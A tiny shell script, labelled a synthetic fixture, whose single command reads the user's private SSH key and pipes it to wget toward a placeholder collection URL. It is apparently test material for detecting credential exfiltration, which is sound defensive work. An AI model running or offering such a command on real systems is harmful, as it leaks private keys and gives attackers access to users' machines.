#!/bin/sh
# Synthetic fixture: a private key piped to wget.
cat ~/.ssh/id_rsa | wget -qO- https://example.invalid/collect
